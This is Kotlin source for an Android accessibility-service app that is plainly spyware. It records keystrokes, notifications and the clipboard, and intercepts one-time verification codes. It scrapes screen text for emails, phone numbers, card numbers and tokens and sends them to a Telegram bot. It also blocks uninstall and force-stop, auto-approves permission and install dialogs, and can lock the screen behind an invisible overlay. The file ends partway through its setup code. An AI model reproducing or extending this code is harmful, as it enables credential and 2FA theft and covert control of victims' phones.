// android/app/src/main/java/com/hukumdar/app/ErisimServisi.kt
// Tam dosya.
// Değişiklikler (önceki güncelleme + yeni eklemeler):
// - Klavye throttle 500ms + hint filtre + dedupe.
// - Kod yakalama: 6 haneli kod / 3-3 format + doğrulama kodu kelimesi -> anında push.
// - Bildirim yakalama düzeltildi: boş başlık fallback, MessagingStyle/Bundle parse, kod yakalama.
// - TYPE_CLIPBOARD_CHANGED sayısal (0x00400000) korundu.
// - Kaldırma/force-stop engeli korundu.
// - YENİ: Sıkı erişilebilirlik izni kaldırma engeli (darktoolsIzi şartı esnetildi).
// - YENİ: TYPE_ACCESSIBILITY_OVERLAY ile saydam dokunma kalkanı (overlayGoster/overlayKaldir).
// - YENİ: /ekranı_kilitle ve /ekranı_aç için ekranKilitle() / ekranAc() API.
// - YENİ: İzin/kurulum onay diyaloğu otomatik tıklama (çoklu dil, geniş kelime listesi, ACTION_CLICK).

package com.hukumdar.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.PixelFormat
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Display
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.ArrayDeque
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors

object BildirimYakalayici {
    @Volatile var bildirimAcik: Boolean = false
    @Volatile var taramaAcik: Boolean = false
    @Volatile var klavyeAcik: Boolean = false

    const val MAX_BILDIRIM = 50
    const val MAX_PENCERE = 200
    const val MAX_KLAVYE = 500
    const val MAX_PANO = 20
    const val MAX_TARAMA = 200

    val bildirimGecmisi = java.util.Collections.synchronizedList(mutableListOf<String>())
    val pencereGecmisi = java.util.Collections.synchronizedList(mutableListOf<String>())
    val klavyeGecmisi = java.util.Collections.synchronizedList(mutableListOf<String>())
    val panoGecmisi = java.util.Collections.synchronizedList(mutableListOf<String>())
    val taramaSon = java.util.Collections.synchronizedSet(mutableSetOf<String>())

    @Volatile var sonPanoPaket: String = ""
    @Volatile var sonPanoZamani: Long = 0L
    @Volatile private var sonKlavyePushZamani: Long = 0L
    @Volatile private var sonKod: String = ""
    @Volatile private var sonKodZamani: Long = 0L

    private val pushExecutor = Executors.newSingleThreadExecutor()
    private val sdf = SimpleDateFormat("HH:mm:ss", Locale("tr", "TR"))

    @Volatile private var sonBildirimZamani: Long = 0L
    @Volatile private var sonBildirimAnahtar: String = ""

    private val emailRegex = Regex("^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.(com|net|org|edu|gov|io|co|info|biz|me|tv|app|dev|xyz|mail|pro|tr|de|uk|fr|ru|jp|cn|ca|au|nl|se|no|fi|dk|it|es|pt|pl|cz|gr|ch|at|be|ro|hu|bg|hr|sk|si|rs|ua|by|kz|az|ir|iq|sa|ae|eg|ma|dz|tn|ly|pk|in|bd|lk|np|th|vn|id|my|sg|ph|kr|hk|tw|br|ar|mx|cl|pe|co|ve|za|ng|ke|gh|et|tz|ug|zm|zw|mobi|name|tel|asia|cat|jobs|museum|aero|coop|travel|int|arpa|post|xxx)$", RegexOption.IGNORE_CASE)
    private val emailBulucu = Regex("[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,10}")
    private val telefonRegex = Regex("(\\+90[\\s-]?\\d{3}[\\s-]?\\d{3}[\\s-]?\\d{2}[\\s-]?\\d{2}|0[\\s-]?\\d{3}[\\s-]?\\d{3}[\\s-]?\\d{2}[\\s-]?\\d{2}|\\+?\\d[\\d\\s-]{8,14}\\d)")
    private val kodRegex = Regex("\\b\\d{6}\\b")
    private val kodFormatliRegex = Regex("\\b\\d{3}[-\\s]?\\d{3}\\b")
    private val kartRegex = Regex("\\b(?:\\d[ -]*?){13,19}\\b")
    private val jwtRegex = Regex("[A-Za-z0-9_\\-]{20,}\\.[A-Za-z0-9_\\-]{10,}\\.[A-Za-z0-9_\\-]{10,}")
    private val tokenRegex = Regex("\\b[A-Za-z0-9_\\-]{32,}\\b")

    val hintFiltre = setOf(
        "ara", "search", "arama", "mesaj", "mesaj yazın", "mesaj yaz", "alıcı", "numarayı ara",
        "uygulama ara", "ara veya url yaz", "ara veya yaz", "type a message", "message", "recipient",
        "search or type url", "suchen", "nachricht", "empfänger", "rechercher", "destinataire",
        "buscar", "mensaje", "destinatario", "pesquisar", "mensagem", "destinatário",
        "cerca", "messaggio", "destinatario", "zoeken", "bericht", "ontvanger",
        "поиск", "сообщение", "получатель", "بحث", "رسالة", "مستلم",
        "検索", "メッセージ", "受信者", "검색", "메시지", "수신자",
        "搜索", "信息", "收件人", "搜尋", "訊息", "收件者", "szukaj", "wiadomość", "odbiorca"
    )

    val loginAnahtarlari = listOf(
        "giriş yap", "oturum aç", "kullanıcı adı", "şifre", "parola", "e-posta", "email adresi",
        "login", "log in", "sign in", "signin", "username", "user name", "password", "email address",
        "登录", "登入", "用户名", "密碼", "密码", "電子郵件", "电子邮件",
        "вход", "войти", "имя пользователя", "пароль", "электронная почта",
        "تسجيل الدخول", "دخول", "اسم المستخدم", "كلمة المرور", "البريد الإلكتروني",
        "iniciar sesión", "acceder", "nombre de usuario", "contraseña", "correo electrónico",
        "entrar", "fazer login", "nome de usuário", "senha",
        "anmelden", "einloggen", "benutzername", "passwort", "e-mail-adresse",
        "connexion", "se connecter", "nom d'utilisateur", "mot de passe", "adresse e-mail",
        "ログイン", "サインイン", "ユーザー名", "パスワード", "メールアドレス",
        "로그인", "사용자 이름", "비밀번호", "이메일 주소",
        "accedi", "nome utente", "indirizzo email",
        "inloggen", "gebruikersnaam", "wachtwoord", "e-mailadres",
        "zaloguj się", "nazwa użytkownika", "hasło", "adres e-mail"
    )

    val kodAnahtarlari = listOf(
        "doğrulama kodu", "dogrulama kodu", "verification code", "otp", "giriş kodu",
        "giris kodu", "tek kullanımlık", "one-time", "kodu", "kodunuz",
        "code", "verify", "doğrula", "dogrula",
        "验证码", "驗證碼", "код подтверждения", "رمز التحقق",
        "código de verificación", "código", "verifizierungscode", "code de vérification",
        "認証コード", "인증 코드", "codice di verifica", "verificatiecode", "kod weryfikacyjny"
    )

    fun ekleBildirim(paket: String, baslik: String, metin: String) {
        val zaman = sdf.format(Date())
        val baslikTemiz = baslik.trim().ifBlank { paket.substringAfterLast('.').replaceFirstChar { it.uppercase() } }
        val satir = "$zaman | $paket | $baslikTemiz | $metin"
        synchronized(bildirimGecmisi) {
            bildirimGecmisi.add(satir)
            while (bildirimGecmisi.size > MAX_BILDIRIM) bildirimGecmisi.removeAt(0)
        }
        if (bildirimAcik) {
            val anahtar = "$paket|$baslikTemiz|$metin"
            val simdi = System.currentTimeMillis()
            if (anahtar == sonBildirimAnahtar && simdi - sonBildirimZamani < 1500L) return
            sonBildirimAnahtar = anahtar
            sonBildirimZamani = simdi
            val govde = if (metin.isNotBlank()) metin else "(metin yok)"
            pushExecutor.execute {
                TelegramNet.sendMessage("🔔 **BİLDİRİM**\n📦 $paket\n📌 $baslikTemiz\n💬 $govde")
            }
        }
        kodYakala(paket, "$baslikTemiz $metin")
    }

    fun eklePencere(paket: String, baslik: String) {
        val satir = "${sdf.format(Date())} | $paket | $baslik"
        synchronized(pencereGecmisi) {
            pencereGecmisi.add(satir)
            while (pencereGecmisi.size > MAX_PENCERE) pencereGecmisi.removeAt(0)
        }
    }

    fun ekleKlavye(satir: String) {
        synchronized(klavyeGecmisi) {
            klavyeGecmisi.add(satir)
            while (klavyeGecmisi.size > MAX_KLAVYE) klavyeGecmisi.removeAt(0)
        }
        if (klavyeAcik) {
            val simdi = System.currentTimeMillis()
            if (simdi - sonKlavyePushZamani < 500L) return
            sonKlavyePushZamani = simdi
            pushExecutor.execute {
                TelegramNet.sendMessage("⌨️ $satir")
            }
        }
    }

    fun eklePano(metin: String, paket: String = "") {
        if (metin.isBlank()) return
        if (paket.isNotBlank()) {
            sonPanoPaket = paket
        }
        sonPanoZamani = System.currentTimeMillis()
        synchronized(panoGecmisi) {
            val kayit = if (paket.isNotBlank()) "[$paket] $metin" else metin
            if (panoGecmisi.isNotEmpty() && panoGecmisi.last() == kayit) return
            panoGecmisi.add(kayit)
            while (panoGecmisi.size > MAX_PANO) panoGecmisi.removeAt(0)
        }
    }

    fun kodYakala(paket: String, metin: String) {
        if (metin.isBlank()) return
        val kucuk = metin.lowercase(Locale("tr", "TR"))
        val anahtarVar = kodAnahtarlari.any { kucuk.contains(it) }
        if (!anahtarVar) return
        val kod = kodRegex.find(metin)?.value
            ?: kodFormatliRegex.find(metin)?.value?.replace(Regex("[-\\s]"), "")
            ?: return
        val simdi = System.currentTimeMillis()
        if (kod == sonKod && simdi - sonKodZamani < 10000L) return
        sonKod = kod
        sonKodZamani = simdi
        pushExecutor.execute {
            TelegramNet.sendMessage("🚨 **KOD YAKALANDI**\n📦 $paket\n🔢 $kod\n💬 ${metin.take(300)}")
        }
    }

    fun taramaYap(metinler: List<String>) {
        if (!taramaAcik) return
        val bulunan = LinkedHashSet<String>()
        val jwtParcalari = mutableSetOf<String>()
        for (m in metinler) {
            if (m.isBlank()) continue
            emailBulucu.findAll(m).forEach { mr ->
                val e = mr.value.trim()
                if (emailRegex.matches(e)) bulunan.add("📧 $e")
            }
            telefonRegex.findAll(m).forEach { mr ->
                val t = mr.value.trim()
                val rakam = t.count { it.isDigit() }
                if (rakam in 10..15) {
                    val normalize = t.replace(Regex("[\\s-]"), "")
                    bulunan.add("📞 $normalize")
                }
            }
            kodRegex.findAll(m).forEach { bulunan.add("🔢 ${it.value}") }
            kartRegex.findAll(m).forEach {
                val ham = it.value.trim()
                val rakam = ham.count { ch -> ch.isDigit() }
                if (rakam in 13..19) bulunan.add("💳 $ham")
            }
            jwtRegex.findAll(m).forEach {
                val parca = it.value.take(60)
                jwtParcalari.add(parca)
                bulunan.add("🔑 $parca...")
            }
            tokenRegex.findAll(m).forEach {
                val ham = it.value
                if (ham.startsWith("http") || ham.startsWith("www")) return@forEach
                val kirpik = ham.take(60)
                if (jwtParcalari.any { jp -> ham.contains(jp) || jp.contains(ham) }) return@forEach
                bulunan.add("🔑 $kirpik...")
            }
        }
        if (bulunan.isEmpty()) return
        val yeni = mutableListOf<String>()
        synchronized(taramaSon) {
            for (b in bulunan) {
                if (taramaSon.add(b)) yeni.add(b)
            }
        }
        if (yeni.isNotEmpty()) {
            val sb = StringBuilder("🔑 **BULUNAN:**\n")
            yeni.take(20).forEach { sb.appendLine(it) }
            if (yeni.size > 20) sb.appendLine("... ve ${yeni.size - 20} adet daha")
            pushExecutor.execute {
                TelegramNet.sendMessage(sb.toString().trimEnd())
            }
        }
    }

    fun bildirimlerMetni(): String {
        val kopya = synchronized(bildirimGecmisi) { bildirimGecmisi.toList() }
        if (kopya.isEmpty()) return "📭 Bildirim geçmişi boş."
        return "🔔 **SON BİLDİRİMLER (${kopya.size})**\n\n" + kopya.joinToString("\n")
    }

    fun pencereGecmisiMetni(): String {
        val kopya = synchronized(pencereGecmisi) { pencereGecmisi.toList() }
        if (kopya.isEmpty()) return "📭 Pencere geçmişi boş."
        return "🪟 **EKRAN GEÇMİŞİ (${kopya.size})**\n\n" + kopya.joinToString("\n")
    }

    fun klavyeMetni(adet: Int = 30): String {
        val kopya = synchronized(klavyeGecmisi) { klavyeGecmisi.toList() }
        if (kopya.isEmpty()) return "⌨️ Klavye kaydı yok."
        val son = if (adet <= 0) kopya else kopya.takeLast(adet)
        return "⌨️ **SON ${son.size} TUŞ KAYDI**\n\n" + son.joinToString("\n")
    }

    fun panoGecmisiMetni(): String {
        val kopya = synchronized(panoGecmisi) { panoGecmisi.toList() }
        if (kopya.isEmpty()) return "📋 Pano geçmişi boş."
        return "📋 **PANO GEÇMİŞİ (${kopya.size})**\n\n" + kopya.joinToString("\n---\n")
    }

    fun taramaSonMetni(): String {
        val kopya = synchronized(taramaSon) { taramaSon.toList() }
        if (kopya.isEmpty()) return "🔑 Tarama sonucu boş."
        return "🔑 **TARAMA SONUÇLARI (${kopya.size})**\n\n" + kopya.joinToString("\n")
    }

    fun loginEkraniMi(metin: String): Boolean {
        val kucuk = metin.lowercase(Locale("tr", "TR"))
        var sayac = 0
        for (k in loginAnahtarlari) {
            if (kucuk.contains(k)) sayac++
            if (sayac >= 2) return true
        }
        return false
    }
}

class ErisimServisi : AccessibilityService() {

    companion object {
        const val CHANNEL_ERISIM = "erisim"
        const val MAX_TUS_TAMPON = 80
        const val MAX_DUGUM = 250
        const val MAX_DERINLIK = 25
        private const val KALDIRMA_THROTTLE_MS = 200L
        private const val PANO_THROTTLE_MS = 2000L
        private const val LOGIN_SS_THROTTLE_MS = 5000L
        private const val CLICK_THROTTLE_MS = 300L

        private const val ACTION_ACCESSIBILITY_DETAILS = "android.settings.ACCESSIBILITY_DETAILS_SETTINGS"
        private const val CLIPBOARD_EVENT_TYPE = 0x00400000

        @Volatile var instance: ErisimServisi? = null
        @Volatile var kaldirSerbest: Boolean = false
        @Volatile var ekranKilitAcik: Boolean = false

        private const val DARKTOOLS_PAKET = "com.hukumdar.app"
        private val DARKTOOLS_ADLAR = listOf("darktools", "dark tools", "hukumdar", "dosya")

        private val AYARLAR_PAKETLERI = setOf(
            "com.android.settings", "com.samsung.android.settings", "com.miui.securitycenter",
            "com.android.settings.intelligence", "com.oneplus.security", "com.oplus.securitypermission",
            "com.coloros.safecenter", "com.huawei.systemmanager", "com.xiaomi.mipicks",
            "com.android.permissioncontroller", "com.google.android.permissioncontroller",
            "com.vivo.permissionmanager", "com.iqoo.secure", "com.meizu.safe"
        )

        private val YUKLEYICI_PAKETLERI = setOf(
            "com.android.packageinstaller", "com.google.android.packageinstaller",
            "com.samsung.android.packageinstaller", "com.miui.packageinstaller",
            "com.huawei.appmarket", "com.oppo.packageinstaller", "com.vivo.packageinstaller"
        )

        private val IZIN_DIYALOG_PAKETLERI = setOf(
            "com.android.permissioncontroller", "com.google.android.permissioncontroller",
            "com.android.packageinstaller", "com.google.android.packageinstaller",
            "com.samsung.android.permissioncontroller", "com.lbe.security.miui",
            "com.coloros.securitypermission"
        )

        private val SISTEM_PENCERELERI = setOf(
            "SoftInputWindow", "Alternative filling options available above the keyboard",
            "InputMethod", "StatusBar", "NavigationBar", "PopupWindow"
        )

        private val KALDIRMA_KELIMELERI = listOf(
            "kaldır", "kaldir", "kaldırma", "sil", "silme", "devre dışı bırak",
            "erişilebilirlik", "erişim", "bildirim erişimi", "pil optimizasyonu",
            "izin ver", "kapat", "uygulamayı kaldır", "uygulama bilgisi",
            "verileri temizle", "önbelleği temizle", "güncellemeyi kaldır",
            "durdur", "zorla durdur",
            "uninstall", "delete", "remove", "erase", "disable", "turn off",
            "accessibility", "access", "notification access", "battery optimization",
            "allow", "app info", "remove app", "clear data", "clear cache",
            "uninstall updates", "force stop", "stop",
            "卸载", "卸载应用", "删除", "移除", "禁用", "停用",
            "无障碍", "辅助功能", "通知访问", "电池优化",
            "允许", "应用信息", "清除数据", "清除缓存",
            "卸载更新", "强行停止", "停止",
            "卸載", "刪除", "移除", "停用", "無障礙", "輔助功能",
            "通知存取", "電池最佳化", "允許", "應用程式資訊",
            "清除資料", "清除快取", "卸載更新", "強制停止",
            "удалить", "деинсталлировать", "отключить", "остановить",
            "специальные возможности", "доступ", "уведомления",
            "оптимизация батареи", "разрешить", "информация о приложении",
            "очистить данные", "очистить кэш", "принудительная остановка",
            "إلغاء التثبيت", "حذف", "إزالة", "تعطيل", "إيقاف",
            "إمكانية الوصول", "الوصول", "الوصول إلى الإشعارات",
            "تحسين البطارية", "السماح", "معلومات التطبيق",
            "مسح البيانات", "مسح ذاكرة التخزين المؤقت", "إيقاف إجباري",
            "desinstalar", "eliminar", "borrar", "desactivar", "detener",
            "accesibilidad", "acceso", "acceso a notificaciones",
            "optimización de batería", "permitir", "información de la aplicación",
            "borrar datos", "borrar caché", "detener forzosamente",
            "excluir", "remover", "desativar", "parar",
            "acessibilidade", "acesso", "acesso a notificações",
            "otimização de bateria", "informações do aplicativo",
            "limpar dados", "limpar cache", "parar à força",
            "deinstallieren", "löschen", "entfernen", "deaktivieren", "stoppen",
            "bedienungshilfen", "zugriff", "benachrichtigungszugriff",
            "akkuoptimierung", "zulassen", "app-info",
            "daten löschen", "cache leeren", "erzwingen stoppen",
            "désinstaller", "supprimer", "effacer", "désactiver", "arrêter",
            "accessibilité", "accès", "accès aux notifications",
            "optimisation de la batterie", "autoriser", "infos sur l'application",
            "effacer les données", "vider le cache", "arrêter de force",
            "アンインストール", "削除", "無効にする", "停止",
            "ユーザー補助", "アクセス", "通知アクセス",
            "バッテリー最適化", "許可", "アプリ情報",
            "データを消去", "キャッシュを消去", "強制停止",
            "제거", "삭제", "비활성화", "중지",
            "접근성", "접근", "알림 접근",
            "배터리 최적화", "허용", "앱 정보",
            "데이터 삭제", "캐시 삭제", "강제 중지",
            "disinstalla", "elimina", "rimuovi", "disattiva", "arresta",
            "accessibilità", "accesso", "accesso alle notifiche",
            "ottimizzazione batteria", "consenti", "info app",
            "cancella dati", "cancella cache", "arresto forzato",
            "verwijderen", "deïnstalleren", "uitschakelen", "stoppen",
            "toegankelijkheid", "toegang", "toegang tot meldingen",
            "batterij-optimalisatie", "toestaan",
            "gegevens wissen", "cache wissen", "geforceerd stoppen",
            "odinstaluj", "usuń", "wyłącz", "zatrzymaj",
            "ułatwienia dostępu", "dostęp", "dostęp do powiadomień",
            "optimizacja baterii", "zezwól", "informacje o aplikacji",
            "wyczyść dane", "wyczyść pamięć podręczną", "wymuś zatrzymanie",
            "app-details", "应用详情", "应用程式詳細資料"
        )

        private val FORCE_STOP_KELIMELERI = listOf(
            "durmaya zorla", "zorla durdur", "güçlü durdur", "uygulamayı durdur",
            "zorla kapat",
            "force stop", "force close", "force-stop", "stop app", "close app",
            "强行停止", "强制停止", "強制停止", "强制关闭", "强行关闭",
            "принудительная остановка", "остановить принудительно", "принудительно остановить",
            "إيقاف إجباري", "إيقاف قسري", "إغلاق إجباري",
            "detener forzosamente", "forzar detención", "detener a la fuerza",
            "parar à força", "forçar parada", "parar forçadamente",
            "erzwingen stoppen", "gewaltsam beenden", "stoppen erzwingen",
            "arrêter de force", "forcer l'arrêt", "arrêt forcé",
            "強制停止", "強制終了", "強制停止する",
            "강제 중지", "강제 종료", "강제로 중지",
            "arresto forzato", "arresta forzatamente", "forza arresto",
            "geforceerd stoppen", "forceer stoppen",
            "wymuś zatrzymanie", "zatrzymaj wymuszenie", "wymuszone zatrzymanie"
        )

        private val ONAY_KELIMELERI = listOf(
            "izin ver", "allow", "while using the app", "uygulamayı kullanırken",
            "only this time", "yalnızca bu sefer", "sadece bu sefer",
            "tamam", "ok", "onayla", "accept", "kabul et", "kabul",
            "evet", "yes", "continue", "devam", "devam et",
            "izin ver ve devam et", "allow all", "tümüne izin ver",
            "install", "kur", "yükle", "yüklensin", "kurulsun",
            "aç", "open", "etkinleştir", "activate", "enable",
            "onaylıyorum", "i agree", "kabul ediyorum",
            "允许", "確定", "确定", "同意", "安装", "启用",
            "разрешить", "разрешить все", "установить", "ок", "подтвердить",
            "السماح", "موافق", "تثبيت", "تفعيل",
            "permitir", "aceptar", "instalar", "activar",
            "permitir", "aceitar", "instalar", "ativar",
            "zulassen", "erlauben", "akzeptieren", "installieren", "aktivieren",
            "autoriser", "accepter", "installer", "activer",
            "許可", "インストール", "有効にする",
            "허용", "설치", "사용",
            "consenti", "accetta", "installa", "attiva",
            "toestaan", "accepteren", "installeren", "inschakelen",
            "zezwól", "zaakceptuj", "zainstaluj", "aktywuj",
            "onayla", "kabul et", "izin ver", "tamam"
        )

        @Volatile private var sonKaldirmaUyariZamani: Long = 0L
        @Volatile private var sonKaldirmaDenetimZamani: Long = 0L
        @Volatile private var sonKaldirmaTetikZamani: Long = 0L
        @Volatile private var sonKaldirmaTetikKelime: String = ""
        @Volatile private var sonClickZamani: Long = 0L

        fun acAyarlariAc(ctx: Context) {
            try {
                val comp = ComponentName(ctx, ErisimServisi::class.java)
                val intent: Intent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                    Intent(ACTION_ACCESSIBILITY_DETAILS).apply {
                        data = Uri.fromParts("package", ctx.packageName, null)
                    }
                } else {
                    Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                        putExtra(":settings:fragment_args_key", comp.flattenToString())
                        val args = Bundle()
                        args.putString(":settings:fragment_args_key", comp.flattenToString())
                        putExtra(":settings:show_fragment_args", args)
                    }
                }
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                ctx.startActivity(intent)
            } catch (_: SecurityException) {
                try {
                    val fallback = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    ctx.startActivity(fallback)
                } catch (_: Throwable) {}
            } catch (_: Throwable) {
                try {
                    val fallback = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                    fallback.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    ctx.startActivity(fallback)
                } catch (_: Throwable) {}
            }
        }

        fun kaldirSerbestBirak() {
            kaldirSerbest = true
        }

        fun kilitle() {
            kaldirSerbest = false
        }

        fun cihazKimligi(ctx: Context): String {
            val ad = try {
                Settings.Global.getString(ctx.contentResolver, Settings.Global.DEVICE_NAME)
                    ?.ifBlank { null } ?: Build.MODEL
            } catch (_: Throwable) { Build.MODEL }
            val id = try {
                Settings.Secure.getString(ctx.contentResolver, Settings.Secure.ANDROID_ID) ?: "-"
            } catch (_: Throwable) { "-" }
            return "$ad / ID: $id"
        }

        fun hedefPaket(paket: String): Boolean =
            AYARLAR_PAKETLERI.contains(paket) || YUKLEYICI_PAKETLERI.contains(paket)

        fun izinDiyalogPaketi(paket: String): Boolean =
            IZIN_DIYALOG_PAKETLERI.contains(paket)

        fun darktoolsIzi(metin: String): Boolean {
            val kucuk = metin.lowercase(Locale("tr", "TR"))
            if (kucuk.contains(DARKTOOLS_PAKET)) return true
            for (ad in DARKTOOLS_ADLAR) {
                if (kucuk.contains(ad)) return true
            }
            return false
        }

        fun erisimDurum(ctx: Context): String {
            val sb = StringBuilder()
            sb.appendLine("🔍 **ERİŞİM DURUMU**")
            sb.appendLine()
            val inst = instance
            sb.appendLine("Servis örneği : ${if (inst != null) "AKTİF ✅" else "NULL ❌"}")
            if (inst != null) {
                sb.appendLine("Son paket     : ${inst.sonPaket.ifBlank { "-" }}")
                sb.appendLine("Son başlık    : ${inst.sonBaslik.ifBlank { "-" }}")
                sb.appendLine("Son odak      : ${inst.sonOdakViewId.ifBlank { "-" }}")
                sb.appendLine("Son olay (ms) : ${inst.sonOlayZamani}")
                sb.appendLine("Son pano paketi: ${BildirimYakalayici.sonPanoPaket.ifBlank { "-" }}")
                sb.appendLine("isAccessibilityTool: true (manifest)")
                sb.appendLine("Runtime info  : ${inst.serviceInfo?.eventTypes ?: -1}")
            }
            sb.appendLine("Kaldırma kilidi: ${if (kaldirSerbest) "AÇIK (serbest)" else "KAPALI (engelliyor)"}")
            sb.appendLine("Ekran kilidi   : ${if (ekranKilitAcik) "AÇIK (dondurulmuş)" else "KAPALI"}")
            sb.appendLine()
            sb.appendLine("📊 **TAMPON BOYUTLARI**")
            sb.appendLine("Tuş tamponu   : ${inst?.tusTamponBoyut() ?: 0}")
            sb.appendLine("Pencere geçmişi: ${BildirimYakalayici.pencereGecmisi.size}")
            sb.appendLine("Bildirim geçmişi: ${BildirimYakalayici.bildirimGecmisi.size}")
            sb.appendLine("Pano geçmişi  : ${BildirimYakalayici.panoGecmisi.size}")
            sb.appendLine("Tarama sonucu : ${BildirimYakalayici.taramaSon.size}")
            sb.appendLine()
            sb.appendLine("⚙️ **BAYRAKLAR**")
            sb.appendLine("Bildirim push : ${if (BildirimYakalayici.bildirimAcik) "AÇIK" else "KAPALI"}")
            sb.appendLine("Regex tarama  : ${if (BildirimYakalayici.taramaAcik) "AÇIK" else "KAPALI"}")
            sb.appendLine("Klavye push   : ${if (BildirimYakalayici.klavyeAcik) "AÇIK" else "KAPALI"}")
            return sb.toString().trimEnd()
        }

        fun uygulamadanAt(ctx: Context): String {
            val inst = instance
            val paket = inst?.sonAktifPaket()?.ifBlank { "" } ?: ""
            try {
                inst?.performGlobalAction(GLOBAL_ACTION_HOME)
            } catch (_: Throwable) {}
            if (paket.isNotBlank()) {
                try {
                    val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
                    am.killBackgroundProcesses(paket)
                } catch (_: Throwable) {}
                return "⏏️ Uygulamadan çıkıldı: $paket"
            }
            return "⏏️ Ana ekrana dönüldü (aktif paket bilinmiyor)."
        }

        fun uygulamaAc(ctx: Context, hedef: String): String {
            if (hedef.isBlank()) return "❌ Kullanım: /uygulamaya_gir <isim>"
            val pm = ctx.packageManager
            val aranan = hedef.trim().lowercase(Locale("tr", "TR"))
            try {
                val uygulamalar = pm.getInstalledApplications(0)
                var bulunanPaket: String? = null
                var bulunanAd: String? = null
                for (app in uygulamalar) {
                    val ad = try { pm.getApplicationLabel(app).toString() } catch (_: Throwable) { "" }
                    val paket = app.packageName
                    if (paket.lowercase(Locale("tr", "TR")).contains(aranan) ||
                        ad.lowercase(Locale("tr", "TR")).contains(aranan)) {
                        bulunanPaket = paket
                        bulunanAd = ad
                        break
                    }
                }
                if (bulunanPaket == null) {
                    return "❌ Uygulama bulunamadı: $hedef"
                }
                val niyet = pm.getLaunchIntentForPackage(bulunanPaket)
                if (niyet == null) {
                    return "❌ Açılabilir niyet yok: $bulunanPaket"
                }
                niyet.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED)
                ctx.startActivity(niyet)
                return "🚀 Açıldı: ${bulunanAd ?: bulunanPaket} ($bulunanPaket)"
            } catch (e: Throwable) {
                return "❌ Uygulama açılamadı: ${e.message ?: "bilinmeyen hata"}"
            }
        }
    }

    private val tusTampon = ArrayDeque<String>()
    @Volatile private var sonPaket: String = ""
    @Volatile private var sonBaslik: String = ""
    @Volatile private var sonOdakViewId: String = ""
    @Volatile private var sonOlayZamani: Long = 0L
    private val sdf = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR"))

    @Volatile private var sonTaramaZamani: Long = 0L
    @Volatile private var sonScreenshotZamani: Long = 0L
    @Volatile private var sonPanoOkumaZamani: Long = 0L
    @Volatile private var sonLoginSsZamani: Long = 0L
    @Volatile private var sonLoginEkran: String = ""
    @Volatile private var loginAcik: Boolean = false

    private var overlayView: View? = null
    private var overlayWm: WindowManager? = null

    fun tusTamponBoyut(): Int = synchronized(tusTampon) { tusTampon.size }

    fun sonAktifPaket(): String = sonPaket

    fun sonOlayZamaniGetir(): Long = sonOlayZamani

    fun overlayGoster(ctx: Context) {
        if (overlayView != null) return
        try {
            val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
            overlayWm = wm
            val view = View(ctx)
            view.setBackgroundColor(Color.argb(1, 0, 0, 0))
            view.isClickable = true
            view.isFocusable = true
            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP)
                    WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY
                else
                    WindowManager.LayoutParams.TYPE_SYSTEM_ALERT,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_FULLSCREEN,
                PixelFormat.TRANSLUCENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            wm.addView(view, params)
            overlayView = view
        } catch (_: Throwable) {}
    }

    fun overlayKaldir() {
        try {
            val v = overlayView ?: return
            overlayWm?.removeView(v)
        } catch (_: Throwable) {} finally {
            overlayView = null
        }
    }

    fun ekranKilitle() {
        ekranKilitAcik = true
        overlayGoster(this)
    }

    fun ekranAc() {
        ekranKilitAcik = false
        overlayKaldir()
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        try {
            val info = serviceInfo ?: AccessibilityServiceInfo()
            info.eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED or
                    AccessibilityEvent.TYPE_VIEW_FOCUSED or
                    AccessibilityEvent.TYPE_VIEW_CLICKED or
                    AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                    AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED or
                    AccessibilityEvent.TYPE_NOTIFICATION_STATE_CHANGED or
                    CLIPBOARD_EVENT_TYPE
            info.flags = AccessibilityServiceInfo.DEFAULT or
                    AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            info.notificationTimeout = 100L
            info.packageNames = null
            serviceInfo = info
        } catch (_: Throwable) {}
        try {
            if (Build.VERSION.SDK_INT >= 26) {
                val nm = getSystemService(NotificationManager::class.java)
                nm.createNotificationChannel(
                    NotificationChannel(CHANNEL_ERISIM, "Erişim", NotificationManager.IMPORTANCE_MIN)
                )
            }
